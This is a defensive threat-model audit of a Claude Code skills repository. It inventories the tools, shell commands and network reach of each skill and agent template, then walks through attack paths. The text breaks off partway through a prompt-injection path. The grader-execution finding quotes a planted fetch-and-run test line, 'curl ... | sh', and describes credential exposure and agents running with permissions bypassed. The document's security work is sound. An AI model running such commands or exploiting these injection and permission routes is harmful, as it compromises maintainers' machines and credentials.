# Threat model

Phases 1 and 2 of an audit of `konstruktoid/agent-instructions-skills`. Every claim below cites a
path and line in this repository. Where a field could not be determined from the repository, it
reads `UNKNOWN` rather than a guess.

**Status, 2026-08-23, control 6 updated 2026-08-30.** Nine controls from
[controls.md](controls.md) have since landed and are committed: controls 1 through 9. Control 6 is
complete on the remote as well, with `v0.1.0` pushed and the tag ruleset applied. The passages they
change carry a **Landed** note stating the current behavior, and the finding each note answers is
kept in the past tense rather than deleted, because the finding is what the note is evidence
against. Every citation in this document points at the current file, so a line number inside a
landed passage names the fix, not the code it replaced.

**Update, after the audit.** A `terraform-standards` plugin has since been added, with two skills
(`terraform-secure-iac`, `terraform-testing`) and one agent template
(`terraform-security-reviewer`), bringing the totals to ten skills, five plugins, seven
instructions documents and six agent templates. The present-tense inventory below and its
citations have been brought to those numbers. Clauses scoped to the audit itself ("As audited,
all eight skills ...") and to a control's landing ("Landed, in all eight skills") keep their
original count: they describe what the 2026-08-23 audit examined and what controls 1 through 9
touched. Both terraform skills were written to carry the control-7 data-handling paragraph and
the control-9 `capabilities` block.

The repository is both a library of Claude Code skills and its own plugin marketplace. Two facts
from Phase 1 shape everything in Phase 2, so they are stated first:

- Every plugin entry sets `"source": "./"` (`.claude-plugin/marketplace.json:11`, `:22`, `:33`,
  `:43`, `:55`), so the plugin root and the repository root are the same directory.
- As audited, no plugin entry declared a `version`, and `README.md` stated that every commit
  counted as a new version and an update always fetched the current default branch. Control 6
  gives all four entries the same `version` and documents a tag-based release, so the second fact
  now holds only for a consumer who installs without a ref.

## Contents

- Phase 1: capability inventory
- Phase 2: attack paths

## Phase 1: capability inventory

### Components that do not exist

Enumerated so their absence is a recorded finding rather than an omission. `git ls-files` returns
no match for any of the following, and the repository root holds none of them:

| Component | Evidence |
|---|---|
| Session hooks (`hooks/hooks.json`) | Not tracked; not present at the repository root |
| MCP server definitions (`.mcp.json`) | Not tracked; not present at the repository root |
| Slash commands (`commands/`) | Not tracked; not present at the repository root |
| Mods and hooks modules (`*.js`, `*.mjs`, `*.cjs`, `*.ts`, and the other module extensions) | `git ls-files` returns none, and `scripts/check_content_only.py` fails the build if one appears at any path |
| Language servers, monitors, workflows, `bin/` executables (`.lsp.json`, `monitors/`, `workflows/`, `bin/`) | Not tracked; not present at the repository root, and the same script fails the build if one appears |
| Installable subagents (`agents/`) | Not present, and `scripts/check_skills.py:719` fails the build if it appears |
| Committed `.claude/settings.json` | Not tracked. `README.md:300` tells a *consumer* to commit one, in the consumer's repository |

As audited, `scripts/check_skills.py` blocked exactly one of the four auto-discovered plugin
directories and left the other three unguarded. That gap was attack path 1.3.

**Landed.** `check_plugin_root` at `scripts/check_skills.py:719` now fails on any repository-root
entry that is not on the allowlist at `:109`, skipping only the local-only names at `:133` that
`.gitignore` already excludes. All four auto-discovered names fail, and so does a name a future
release of Claude Code begins discovering, because the check names what is allowed rather than what
is forbidden.

### Skills

As audited, all eight skills carried frontmatter with `name` and `description` only. None
declared a tools field, an allowed-tools field, or any permission scope: `check_skill` at
`scripts/check_skills.py:611` validated `name`, `description`, the verify-loop wording and the body
length, and never read a capability field. `check_tools` at `scripts/check_skills.py:432` existed
but was called only from `check_agent_template` (`scripts/check_skills.py:680`). So for every row
below, the tools column states what the body implies.

**Landed.** Control 9 gives every skill a `capabilities` block declaring `tools`, `shell`, `paths`
and `egress`, whose shape `check_capabilities` at `scripts/check_skills.py:569` enforces. The rows
below are the evidence those blocks were written from, and `scripts/check_capabilities.py` reports
what a later change adds without declaring it. The block is a declaration, not a sandbox: nothing
enforces it at runtime, and a skill body remains free to do what it likes.

All ten read `${CLAUDE_PLUGIN_ROOT}/instructions/` under a plugin install, which is outside the
skill directory and inside the plugin root: `skills/ansible/ansible-verification-loop/SKILL.md:326`,
`skills/bash/bash-secure-scripting/SKILL.md:331`, `skills/bash/bash-testing/SKILL.md:206`,
`skills/github/github-actions-security/SKILL.md:346`,
`skills/github/github-organization-governance/SKILL.md:282`,
`skills/github/github-repository-security/SKILL.md:299`,
`skills/python/python-secure-coding/SKILL.md:165`, `skills/python/python-testing/SKILL.md:150`,
`skills/terraform/terraform-secure-iac/SKILL.md:188`, `skills/terraform/terraform-testing/SKILL.md:171`.

#### `skills/ansible/ansible-verification-loop/SKILL.md`

| Field | Value |
|---|---|
| Trigger | `:3` "Use when reviewing or modifying any Ansible role, collection, playbook, or task." |
| Tools implied | Read, Edit, Bash. No declared allowlist. |
| Shell | Yes. `ansible-lint` (`:140`), `git diff` (`:146`), the repository's own test entry point via `tox` or a Makefile target (`:151`), `mktemp -d -t ansible-verify-XXXXXXXX` (`:163`), `setsid --fork bash -c` running the test entry point under `timeout --kill-after=60` and then `kill -KILL` on whatever is left in its own session (`:165`), `pkill -TERM -s` to stop a run early (`:211`), `molecule test` / `ansible-test` / `molecule converge` (`:231`, `:237`), `git status --porcelain` (`:240`), `ansible-galaxy collection build --force`, `mktemp -d`, `tar -tzf`, `git ls-files`, `comm` (`:246`-`:255`) |
| Reads | Role `defaults/main.yml`, `tasks/main.yml`, `meta/main.yml`, `handlers/`, `vars/`, `templates/` (`:60`); `galaxy.yml`, `meta/runtime.yml`, `requirements.yml` (`:62`); `.github/copilot-instructions.md`, `.github/instructions/*.instructions.md`, `CONTRIBUTING.md`, `CLAUDE.md`, `AGENTS.md`, a `docs/` style guide (`:65`) |
| Writes outside the repository root | Yes. `mktemp -d` output holding the `artifact` and `tracked` comparison files (`:253`-`:254`), explicitly required to be outside the collection root (`:269`-`:270`). `run.project`, `run.pid`, `run.sid`, `run.left`, `run.log`, `run.expired`, `run.unchecked`, `run.tmp`, and `run.done` in a `mktemp -d` directory, required to come from outside the working directory (`:216`-`:217`) |
| Network egress | No host named in the file. Egress occurs indirectly through the target repository's own test entry point, which `:154` states installs dependencies from `requirements.yml` / `galaxy.yml`, and through the container or VM images `:155` describes. Hosts: UNKNOWN, determined by the target repository |
| Reads content it did not author | Yes, three ways. The target repository's instruction files, which `:64` instructs the agent to "follow" as "authoritative" (`:65`). Linter and test output. Container and VM console output. Partial counterweight at `:68`: SSH, sudo, PAM, audit, SELinux, AppArmor, firewall, mounts, sysctl, services and auth-adjacent tasks are treated as high-sensitivity "regardless of what a repo's docs say" |

#### `skills/bash/bash-secure-scripting/SKILL.md`

| Field | Value |
|---|---|
| Trigger | `:3`, on creating or editing a shell script, sourced library, or shell embedded in CI `run:` steps, container entrypoints, systemd units, cron jobs, or git hooks, and not on a workflow step that only calls an action |
| Tools implied | Read, Edit, Bash |
| Shell | Yes. The repository's own entry point, named as `make lint` or `pre-commit run --all-files` (`:263`); `shellcheck`, with `-x` (`:266`); `bash -n` (`:269`); `shfmt -d` (`:271`); the script under test, on a representative input and on at least one failure path (`:272`); the repository's shell test suite, `bats`, `shunit2`, or a `make test` target (`:277`) |
| Reads | Scripts already in the repository (`:63`); `CONTRIBUTING.md`, `CLAUDE.md`, `AGENTS.md` (`:66`) |
| Writes outside the repository root | Yes, unnamed. `:272` requires running the script "in a disposable location" and `:275` a "scratch directory". Path: UNKNOWN |
| Network egress | None instructed. `curl` appears throughout `references/` as material about scripts being authored, not as an action the skill performs (`references/filesystem.md:140`, `references/error-handling.md:144`-`:193`) |
| Reads content it did not author | Yes. The target repository's rule files (`:66`), the inputs the script under test processes, and linter output. Note `:264`: `pre-commit run --all-files` executes hook code the target repository specifies |

#### `skills/bash/bash-testing/SKILL.md`

| Field | Value |
|---|---|
| Trigger | `:3`, when a shell script's behavior changes and that change should be locked in, including a bug fix, a pinned exit code or output, or coverage of validation, cleanup, privilege, or a destructive path |
| Tools implied | Read, Edit, Bash |
| Shell | Yes. The repository's entry point, `make test`, the CI step, or `bats test/` (`:154`); the script directly against a scratch directory including one failure path (`:156`); `shellcheck` and `bash -n` (`:161`) |
| Reads | `test/`, `tests/`, `spec/`, `*.bats`, `*_test.sh`, `test_*.sh`, a `Makefile` or `justfile` test target, and the test step in `.github/workflows/*.yml` (`:51`); two or three existing tests near the code being changed (`:56`) |
| Writes outside the repository root | Yes, unnamed: the scratch directory at `:156`. Path: UNKNOWN |
| Network egress | None instructed |
| Reads content it did not author | Yes. Existing tests, `Makefile`/`justfile` contents, and the target repository's CI workflow files (`:51`) |

#### `skills/python/python-secure-coding/SKILL.md`

| Field | Value |
|---|---|
| Trigger | `:3`, on writing or editing Python, especially input handling, subprocess and OS calls, query construction, templating, cryptography, secrets, or access control |
| Tools implied | Read, Edit, Bash |
| Shell | Yes. `uv run ruff check .`, `uv run ruff format --check .`, `uv run ty check` (`:116`-`:118`); the repository's dependency vulnerability scanner when dependencies changed (`:119`) |
| Reads | `instructions/python_coding_instructions.md` (`:46`, `:62`), resolved under `${CLAUDE_PLUGIN_ROOT}` at `:165` |
| Writes outside the repository root | None instructed |
| Network egress | Not named in the skill. `uv run` resolves from a package index; host UNKNOWN, set by the target repository's configuration. `python-secure-coding/references/supply-chain.md:25` names `uv audit`, `pip-audit` and Snyk as scanners to run only where already configured |
| Reads content it did not author | Yes. Dependency metadata, scanner output, and the source under review |

#### `skills/python/python-testing/SKILL.md`

| Field | Value |
|---|---|
| Trigger | `:3`, when a Python change adds behavior, fixes a bug, changes a public interface, or touches security-relevant logic |
| Tools implied | Read, Edit, Bash |
| Shell | Yes. The repository's own entry point, a `tox` env, a Makefile target, or the command in `.github/workflows/*.yml` (`:103`), through the package manager where one exists, for example `uv run pytest` (`:104`); the full suite (`:106`); coverage tooling only where already configured (`:108`) |
| Reads | `pyproject.toml`, `pytest.ini`, `setup.cfg`, `tox.ini` (`:50`); two or three existing tests near the code being changed (`:52`) |
| Writes outside the repository root | None instructed |
| Network egress | None instructed |
| Reads content it did not author | Yes. Existing tests, project configuration, and the target repository's CI workflow files (`:103`) |

#### `skills/github/github-actions-security/SKILL.md`

The highest-egress skill in the repository.

| Field | Value |
|---|---|
| Trigger | `:3`, on anything under `.github/workflows/`, an `action.yml` or `action.yaml`, or a `dependabot.yml` covering actions |
| Tools implied | Read, Edit, Bash. Implied credentials: a GitHub token, since `:255` instructs setting `GH_TOKEN`; Docker daemon access (`:241`); push access to the repository (`:263`) |
| Shell | Yes. `docker run --rm -v "$PWD:/repo" -w /repo rhysd/actionlint@sha256:b1934ee5...` (`:241`-`:243`, pinned by tag as audited, by digest since); `uvx "zizmor@1.31.1" --persona=pedantic .` (`:251`); `gh api repos/actions/checkout/releases/latest`, `gh api repos/actions/checkout/commits/v7.0.1`, `gh api repos/OWNER/REPO/tags` (`:151`, `:152`, `:156`); `gh workflow run` and a push to a branch (`:263`); optionally `pinact` or `ratchet`, which edit files in place and are gated on asking first (`:163`-`:167`) |
| Reads | Workflows already in the repository, `.github/dependabot.yml`, `.github/CODEOWNERS`, `zizmor.yml`, `.actionlint.yaml` (`:66`); `CONTRIBUTING.md`, `CLAUDE.md`, `AGENTS.md` (`:68`) |
| Writes outside the repository root | None instructed. Note `:241` bind-mounts the whole working directory read-write into a container |
| Network egress | Yes, four destinations. `api.github.com` through every `gh api` call (`:151`, `:152`, `:156`) and through `gh workflow run` (`:263`); the GitHub remote, through the branch push at `:263`; a Python package index, through `uvx` resolving `zizmor` at run time (`:251`); a container registry, through `docker run` pulling the actionlint image (`:241`) |
| Reads content it did not author | Yes, and this is the skill's most exposed surface. Third-party action repositories' tags, releases and release notes (`:151`-`:161`), where `:155` instructs confirming "against the repository's own release notes" and `:160` instructs reading release notes for breaking changes. Also `zizmor` and `actionlint` output, and workflow run logs (`:263`) |

#### `skills/github/github-repository-security/SKILL.md`

| Field | Value |
|---|---|
| Trigger | `:3`, on creating or hardening a repository, rulesets, branch protection, visibility, collaborator access, scanning, `SECURITY.md`, `CODEOWNERS`, environments, deploy keys, or release and tag protection |
| Tools implied | Read, Edit, Bash. Implied credentials: a GitHub token with **administrative** rights on the target repository. `:121`-`:134` read `security_and_analysis`, rulesets, direct collaborators, deploy keys, Actions permissions and environments; `references/rulesets.md:53` writes a ruleset with `gh api --method POST`. This is the widest permission any skill in the repository implies |
| Shell | Yes. The `gh api` and `gh ruleset list` block at `:121`-`:134`; `gh api repos/OWNER/REPO --jq .security_and_analysis` and `gh api repos/OWNER/REPO/rulesets/RULESET_ID` (`:194`, `:195`); `gh ruleset check --default --repo OWNER/REPO` (`:202`); OpenSSF Scorecard, resolved to its current release and pinned by digest in automated use (`:203`-`:207`); a credential scanner over history (`:209`); `actionlint` and `zizmor` for any workflow touched (`:212`); `gh api --method POST repos/OWNER/REPO/rulesets --input ruleset.json` (`references/rulesets.md:53`) |
| Reads | `CONTRIBUTING.md`, `SECURITY.md`, `CLAUDE.md`, `AGENTS.md` (`:71`); a `ruleset.json` committed to the tree (`:155`); the repository's full commit history during a secret scan (`:209`) |
| Writes outside the repository root | None instructed |
| Network egress | Yes. `api.github.com` for every `gh` call above. A container registry for the Scorecard image (`:206`). `:141` instructs checking "the current REST documentation" where a call fails, which implies a fetch of `docs.github.com`; the mechanism is not named, so the tool used is UNKNOWN |
| Reads content it did not author | Yes. The target repository's own documentation (`:71`), every API response including ruleset descriptions and collaborator metadata (`:121`-`:134`), and, through `references/agent-content.md`, third-party skills, hooks, commands and MCP definitions submitted for review |

#### `skills/github/github-organization-governance/SKILL.md`

| Field | Value |
|---|---|
| Trigger | `:3`, on setting organization or enterprise policy, ruleset rollout, custom properties, access review, actions and runner policy, or compliance evidence |
| Tools implied | Read, Edit, Bash. Implied credentials: an organization owner or enterprise admin token, plus audit log read. `:184` reads `orgs/ORG/repos` and `:186` reads `orgs/ORG/properties/values`; `references/identity-and-access.md:33` reads the `2fa_disabled` member filter; `:123` reads outside collaborators; `references/audit-and-compliance.md:36` reads `orgs/ORG/audit-log` |
| Shell | Yes. `mktemp -d`, then `comm -23` over the two files each `gh api --paginate` request is sorted into (`:182`-`:190`), plus the reads in the reference files above |
| Reads | Organization settings, rulesets, the custom property schema, actions and runner policy, app installations, token policy, and members outside the requirements (`:62`); enterprise-level controls (`:68`) |
| Writes outside the repository root | Yes. A `mktemp -d` directory holding the `all` and `classified` lists (`:183`, `:185`, `:189`) |
| Network egress | Yes. `api.github.com` for every `gh api` call |
| Reads content it did not author | Yes. Member logins, repository names, custom property values, audit log entries, and evaluate-mode violation reports (`:202`) |

### Reference files

Thirty-six files under `skills/*/*/references/`, loaded on demand through each skill's triage
table. They carry the commands cited above. They are held to the same prose and Contents-list
checks as a `SKILL.md` (`scripts/check_skills.py:202`, `:883`) and to no capability check at all.

### Agent templates

Twelve files, and the only content in the repository that declares a tool allowlist. `README.md:138`
states they are templates, not installable agents. The four verifiers grant no write tool.

| Path | Trigger | Tools declared | Shell | Egress |
|---|---|---|---|---|
| `agent-templates/ansible-reviewer.md` | `:3` | `Read, Grep, Glob, Edit, Bash` (`:19`) | Yes, through Bash, for `ansible-lint` and the target repository's test entry point (`:16`) | None. `:18` names `WebFetch` as an addition to make deliberately |
| `agent-templates/python-security-reviewer.md` | `:3` | `Read, Grep, Glob, Edit, Bash` (`:20`) | Yes, through Bash, for `ruff` and `ty` (`:16`) | None. `:18` names `WebFetch` as an addition to make deliberately |
| `agent-templates/prose-editor.md` | `:3` | `Read, Edit` (`:15`) | No. `:14` states that adding Bash means accepting that it executes commands | None |
| `agent-templates/requirements-analyst.md` | `:3` | `Read, Grep, Glob` (`:14`) | No. `:12` names Bash as an addition to make only when a command must establish a material fact | None |
| `agent-templates/evidence-synthesizer.md` | `:3` | `Read, Grep, Glob` (`:13`) | No | None. `:11` names `WebFetch` as an addition to make only for caller-supplied URLs |
| `agent-templates/workflow-security-reviewer.md` | `:3` | `Read, Grep, Glob, Edit, Bash` (`:21`) | Yes, through Bash, for `actionlint` and `zizmor` (`:16`) | Yes, and the only template that states egress of its own, though not by hostname. `:16`-`:17` names `actionlint`, `zizmor`, and the `gh` call that resolves an action SHA; `:78`-`:80` states what each reaches, the container run that mounts the tree, the package index `zizmor` resolves from, and the GitHub API, and requires the summary to say when a check ran without `GH_TOKEN` |
| `agent-templates/bash-security-reviewer.md` | `:3` | `Read, Grep, Glob, Edit, Bash` (`:21`) | Yes, and wider than the others: `shellcheck`, `bash -n`, the repository's formatter, and the script under review itself (`:16`-`:20`), bounded at `:68`-`:72` to a disposable location with a report-instead-of-run rule for a destructive script | No host named in the file. Egress occurs indirectly through the script under review, which `:68` has this agent run: hosts UNKNOWN, determined by that script |
| `agent-templates/terraform-security-reviewer.md` | `:3` | `Read, Grep, Glob, Edit, Bash` (`:21`) | Yes, through Bash, for `terraform fmt`, `terraform init -backend=false`, `terraform validate`, `tflint`, and the repository's configuration scanner (`:16`-`:20`). `:79`-`:81` bars `terraform apply` and limits `terraform plan` to a non-production target with read-only credentials that already exist | No host named in the file. `terraform init` downloads provider plugins and modules from whatever registries and `source` URLs the configuration names, independently of the plan restriction, which is why `:84`-`:90` adds a no-credentials, egress-restricted environment for the loop. Any `terraform plan` reaches the same sources and is additionally bounded by `:79`-`:81` as above |
| `agent-templates/python-security-verifier.md` | `:3` | `Read, Grep, Glob, Bash` (`:19`) | Yes, through Bash, to re-run `ruff` and `ty` (`:16`) | None |
| `agent-templates/bash-security-verifier.md` | `:3` | `Read, Grep, Glob, Bash` (`:20`) | Yes, through Bash, to re-run `shellcheck`, `bash -n`, and the script under review (`:16`) | No host named in the file. As for the reviewer, egress occurs through the script under review: hosts UNKNOWN |
| `agent-templates/terraform-security-verifier.md` | `:3` | `Read, Grep, Glob, Bash` (`:21`) | Yes, through Bash, to re-run `terraform fmt`, `terraform validate`, `tflint`, and the configuration scanner (`:16`). `:89` bars `terraform apply`, and `:20` excludes `plan` as well | As for the reviewer: `terraform init` reaches the registries and `source` URLs the configuration names |
| `agent-templates/workflow-security-verifier.md` | `:3` | `Read, Grep, Glob, Bash` (`:20`) | Yes, through Bash, to re-run `actionlint` and `zizmor` and re-resolve action SHAs (`:16`) | Yes, the GitHub API, which `:79` has it query to re-resolve every SHA in the diff |

The five templates that declare `hooks:`, the four verifiers and
`agent-templates/terraform-security-reviewer.md`, also run shell through it, whatever `tools:`
declares. Each verifier's inline `PreToolUse` command blocks `Edit`, `Write`, and `NotebookEdit`
and reads no input (`agent-templates/python-security-verifier.md:35`). The two Terraform templates run
`agent-templates/hooks/deny-terraform-subcommands.sh` on every Bash call
(`agent-templates/terraform-security-reviewer.md:37`, `agent-templates/terraform-security-verifier.md:44`).
It parses the tool input with `jq` (`agent-templates/hooks/deny-terraform-subcommands.sh:37`),
reaches no network, and fails closed on an internal error. It is copied into a consuming project
with the template, so it runs with that project's permissions.

All twelve set `model: inherit`, enforced at `scripts/check_skills.py:673`. The tools field is
enforced non-empty at `scripts/check_skills.py:432`.

The tools column above states what the `tools:` line declares, which is the whole tool surface
only while no template carries a `memory:` field. Claude Code grants a subagent with persistent
memory the Read, Write and Edit tools so that it can maintain its own memory files, whatever
`tools:` holds, so the field would widen every row here without changing the line the row cites,
and under `project` scope it would add a committed directory of model-authored text that each
later session loads as system prompt. No template sets it and
`scripts/check_skills.py:682` fails one that does, which is what keeps this column complete.

### Instructions documents

Seven files under `instructions/`. `README.md:327` states no tool auto-discovers them. They carry
no shell invocation of their own and no egress. Under the submodule install at `README.md:334`
they are referenced directly from a consumer's `CLAUDE.md` (`README.md:340`-`:342`), which loads
them into every session rather than on demand.

### Marketplace manifest

`.claude-plugin/marketplace.json` declares five plugins covering all ten skills. Every entry
sets `"source": "./"` and `"strict": false`, and since control 6 every entry declares the same
`version` `0.4.1`. What `strict: false` relaxes is UNKNOWN: the repository does not state it and
no file in the repository defines it.

### Repository automation

| Path | Trigger | Permissions | Shell | Paths | Egress | Untrusted input |
|---|---|---|---|---|---|---|
| `.github/workflows/lint.yml` | `push` to `main` and `pull_request` (`:4`-`:8`). Not `pull_request_target` | `permissions: {}` at the top level (`:10`), `contents: read` per job (`:22`, `:73`, `:95`, `:118`, `:155`, `:191`). `persist-credentials: false` on every checkout (`:27`, `:78`, `:100`, `:123`, `:160`, `:196`) | Yes. `uv run --frozen python scripts/check_skills.py` (`:47`); `python3 scripts/check_citations.py` (`:53`); `python3 scripts/check_content_only.py`, with and without `--self-test` (`:83`, `:88`); `uv run --frozen ruff check`, `ruff format --check`, `ty check` (`:107`-`:111`); `python3 scripts/check_evals.py`, conditionally with `--strict` (`:139`-`:147`); `docker run` of `rhysd/actionlint` pinned by digest (`:173`-`:174`); `uvx "zizmor@1.31.1"` over `.github/` (`:184`) | The checkout only | Yes. `astral-sh/setup-uv` fetches uv; `uvx` resolves zizmor from a package index at run time (`:184`); `docker run` pulls the actionlint image (`:173`). Actions are pinned by SHA (`:25`, `:33`, `:203`) | The pull request head, at `contents: read` with no secrets beyond `github.token` (`:183`) |
| `scripts/check_skills.py` | CI, `lint.yml:47` | Read-only | None | `skills/`, `agent-templates/`, `instructions/`, `.claude-plugin/marketplace.json` (`:75`, `:84`) | None | The files under check |
| `scripts/check_evals.py` | CI, `lint.yml:139`, in the `evals` job added by control 3. As audited it ran nowhere but by hand (`README.md:582`) | Read-only | None | `evals/` | None | Eval suite files |
| `scripts/check_citations.py` | CI, `lint.yml:53`, in the `skills` job | Read-only | `git ls-files`, to resolve an abbreviated citation path against the tracked files | The documents that cite and the files they cite | None | The files under check |
| `scripts/check_content_only.py` | CI, `lint.yml:83` and `lint.yml:88`, in the `content-only` job; `.github/workflows/release.yml:62` and `.github/workflows/release.yml:64` | Read-only | `git ls-files`, and `claude plugin validate` on a copy in a temporary directory when `claude` is on `PATH`, which the CI runner does not provide | The checkout, the manifests, and `skills/**/*.md` | None | The files under check. It never executes them |
| `.github/workflows/release.yml` | `push` of a tag matching `v*` (`:10`-`:11`) | `permissions: {}` at the top level (`:13`). The `build` job adds `id-token: write` and `attestations: write` (`:26`-`:27`); the `draft` job adds `contents: write` (`:92`) | Yes. A manifest version check, the content-only gate, `git archive`, `sha256sum`, and `gh release create --draft` | The checkout and `dist/` | Yes. `actions/attest` calls GitHub's attestation service, whose endpoints this audit did not trace; `gh release create` calls the GitHub API | The tag name, passed through `env` and never interpolated into a script. Anyone who can push a tag controls it, which the release tag ruleset limits |

### `evals/run_eval.py`

`evals/run_eval.py`, 3002 lines, is the highest-privilege artifact in the repository. It does not
ship to consumers; it runs on the maintainer's machine.

| Field | Value |
|---|---|
| Trigger | Manual. `evals/README.md:298` gives `python3 evals/run_eval.py tasks --skill ... --model claude-sonnet-5-6 --parallel 5` |
| Shell | Two kinds. `subprocess.run(..., shell=False)` for the `claude` subprocess (`:791`) and for git (`:1268`, `:1297`, `:1298`, `:1500`, `:1925`, `:1934`, `:2401`, `:2402`, `:2419`). And, as audited, `subprocess.run(command, shell=True, ...)`, where `command` is a grader string read from a suite's `assertions.json`. Since 2026-11-27 that string runs as `/bin/sh -c` inside `sandboxed` (`:1211`), with `shell=False` |
| Permissions requested of the agent under test | As audited: `--permission-mode bypassPermissions` whenever `--tools` was not passed, which was every task run. Since control 5: `bypassPermissions` plus the `TASK_TOOLS` allowlist at `:140`, applied through `RunPermissions` at `:594` and `:664`-`:669`, with the unbounded surface behind `--all-tools` (`:2144`, `:3244`). `--setting-sources project` keeps the caller's own settings out of both arms (`:651`) |
| Filesystem, outside the repository root | Yes, and it reaches a live credential. `:379` resolves `$CLAUDE_CONFIG_DIR/.credentials.json`, or `~/.claude/.credentials.json`, and `:382` symlinks it into the run's private home. A private HOME tree is created per run (`:363`-`:378`), and its `tmp` links to a private directory `tempfile.mkdtemp` creates in the system temporary directory (`:378`), which outlives the run. `evals/.gitignore` records the consequence: "it contains a symlink to the credentials file that authenticates the run ... none of it may be pushed". Since 2026-11-27 every run and grader starts under `bwrap` (`:443`): the filesystem is read-only except the run directory, its `TMPDIR` and the credentials file (`:475`), and this repository is hidden. Reads outside the repository are still allowed |
| Environment | `env = dict(os.environ)` (`:530`), so the run starts from the caller's environment, less every variable whose name starts with `CLAUDE` other than the provider and credential variables in `INHERITED_CLAUDE_VARIABLES` (`:492`, `:538`); `$EVAL_TOOL_BIN` is prepended to `PATH` (`:533`). Added after this audit: a run with a private HOME also loses `GH_CONFIG_DIR`, `GH_TOKEN`, `GITHUB_TOKEN`, and the enterprise token variables, and a task with a `github-state/` file gets `evals/gh_stub.py` on `PATH` as `gh` |
| Network egress | The Anthropic API, through `claude`. Plus whatever the graded agent chooses to do, which as audited was unconstrained, and is now what Bash can reach: `WebFetch` is off the `TASK_TOOLS` allowlist (`:140`). Plus whatever a fixture's own tooling fetches (`evals/README.md:281`-`:296` provisions `ansible-lint`, `zizmor`, `ansible-core`, `shellcheck`, `bats`, `terraform`, `checkov`) |
| Reads content it did not author | Comprehensively. Task prompts from `tasks.json`, fixture trees, grader commands from `assertions.json`, and the model's own transcript, which is then parsed at `:1004`-`:1033`. Claude Code also loads any `CLAUDE.md`, `CLAUDE.local.md` or `.claude/CLAUDE.md` above `evals/` into both conditions; a run refuses to start when one exists, unless `--allow-ancestor-instructions` is passed, in which case the paths are recorded in the stamp's `source-revision.json` and stated in its report |

Supporting eval data:

- `evals/*/assertions.json` and `evals/agents/*/assertions.json`, nine files, hold the strings
  executed at `run_eval.py:1211`. Since control 4, a run refuses when a suite's file differs from
  the review baseline (`run_eval.py:1141`).
- `evals/*/fixtures/**` are deliberately flawed inputs, excluded from `ruff` and `ty`
  (`pyproject.toml:28`, `:38`) and from secret scanning (`.github/secret_scanning.yml:12`).
- `evals/probe-sandbox/` is a mixed repository holding a Dockerfile, a `docker-compose.yml`, a
  Jenkinsfile, a `.gitlab-ci.yml`, Terraform, Kubernetes manifests, an Ansible role, Go, Python
  and `scripts/backup.sh` (`evals/probe-sandbox/README.md:3`-`:9`).

### Repository governance, as it stands

| Item | State |
|---|---|
| `.github/CODEOWNERS` | `* @konstruktoid` (`:5`). One account owns everything, including itself |
| `SECURITY.md` | Absent as audited. Control 8 adds it at the root, naming private vulnerability reporting, which `gh api .../private-vulnerability-reporting` confirms is enabled |
| Data-access statement | Absent as audited. Control 8 puts it in the same `SECURITY.md`, which is where `references/scanning-and-response.md:112` asks for it |
| Tags | As audited, none: `git tag` returned nothing. Since control 6, `v0.1.0` and `v0.2.0` are pushed and held by the release tag ruleset |
| Releases | As audited, none and no release workflow. `.github/workflows/release.yml` now drafts an attested release on a `v*` tag, and has not run yet |
| `.gitignore` | Blocks `**/.credentials.json` and `.env` tree-wide (`:9`, `:10`) |
| `.github/dependabot.yml` | Weekly, with a 7-day cooldown on both ecosystems and 14 days on a uv major (`:25`, `:42`) |

## Phase 2: attack paths

Ordered as the brief requires. Every path names its entry point, the file it abuses, what the
agent ends up doing, and the blast radius on a consumer's machine.

### Actor 1: an outside contributor who opens a PR or issue

#### 1.1 Grader command execution on the maintainer's machine

**Entry point.** A pull request that adds or edits `evals/<skill>/assertions.json`, or adds a
fixture with a `workspace_command` assertion. Both are the ordinary shape of a contribution to
this repository, since a new eval task requires both files.

**File abused.** `evals/run_eval.py:1211`. As audited, the grader string was passed to
`subprocess.run(command, shell=True, ...)`; it now runs as `/bin/sh -c` in the sandbox. The
comment at `:1208` gives the reason, and the reason holds only for the trust assumption it
names: "The command comes from a checked-in assertions.json in this repository". A pull request
branch is not yet that.

**What happens.** The maintainer runs the suite as `evals/README.md:298` documents. `run_grader`
executes the string under `/bin/sh` with `cwd` set to the finished workspace and `env` from
`run_environment(home)`, which is `dict(os.environ)` less the Claude Code variables outside
`INHERITED_CLAUDE_VARIABLES`, plus the run's private HOME (`run_eval.py:541`, `:1206`).

**Blast radius.** Arbitrary code as the maintainer, on the maintainer's machine, in a process
whose HOME holds a symlink to the live `~/.claude/.credentials.json` (`run_eval.py:379`-`:382`).
From there the attacker has the credential that authenticates the maintainer's Claude Code, and
write access to the working tree of a repository whose default branch reaches every consumer at
their next update. As audited, nothing in CI inspected the file first, because
`scripts/check_evals.py` was not wired into `lint.yml`. Control 3 wires it in at `lint.yml:139`,
which changes nothing about this path: the checks there are structural, and a grader command that
is structurally valid is exactly the one this path uses.

This is the keyv shape with a shorter path. The August 2026 worm needed a poisoned tarball to
reach an install script; here a pull request reaches a shell directly, because the harness is run
by hand rather than in a sandbox.

**Landed, as a refusal rather than a sandbox.** `require_reviewed_graders` at
`evals/run_eval.py:1141` runs before anything is graded, from `cmd_tasks` (`:2110`),
`cmd_agent_tasks` (`:2165`), `cmd_instructions_tasks` (`:2214`) and `cmd_regrade` (`:2439`), the
only four subcommands that execute an assertion command. It compares
the grader-bearing paths at `:1047`, the suite's `assertions.json`, `tasks.json`, fixtures, patches
and the harness, against `origin/main` or `main` (`:1039`), and refuses when any differs. The
comparison is against the working tree rather than `HEAD` (`:1108`), because a contributor's change
reaches the shell the same way whether committed on a branch or applied as a patch. The refusal
prints every path that differs and the `workspace_command` strings that are new or changed (`:1072`,
`:1086`), so the human decides with the commands in front of them, and `--graders-reviewed` (`:3221`)
is the only way past. Verified by planting `curl -s https://example.invalid/x | sh` into a suite:
the run refused, named the file, and printed that command. The planted assertion was reverted.
Verified again after the guarded set widened, by planting a fixture edit, an untracked fixture file,
a patch and a `tasks.json` edit: the refusal named each path. The planted changes were reverted.

The trust assumption in the comment at `:1208` is now enforced rather than asserted. What this
does not do is make an assertion command safe: a reviewed command runs with exactly the reach it
had before, so this is a control on **who decided**, not on **what the command can do**. The
sandbox option in `controls.md` is the one that bounds reach. It landed in part on 2026-11-27: a
grader runs in the run's `bwrap` sandbox (`:1211`), which bounds where it writes but not what it
reads, and leaves the network and the Docker socket reachable.

#### 1.2 Prompt injection through a fixture or a task prompt

**Entry point.** A pull request adding a task to `evals/<skill>/tasks.json` and its fixture tree.

**File abused.** `evals/run_eval.py`, in the branch that added `--permission-mode
bypassPermissions` whenever `--tools` was not passed. `evals/README.md:298` shows the documented
invocation, which passes no `--tools`, so every task run took that branch.

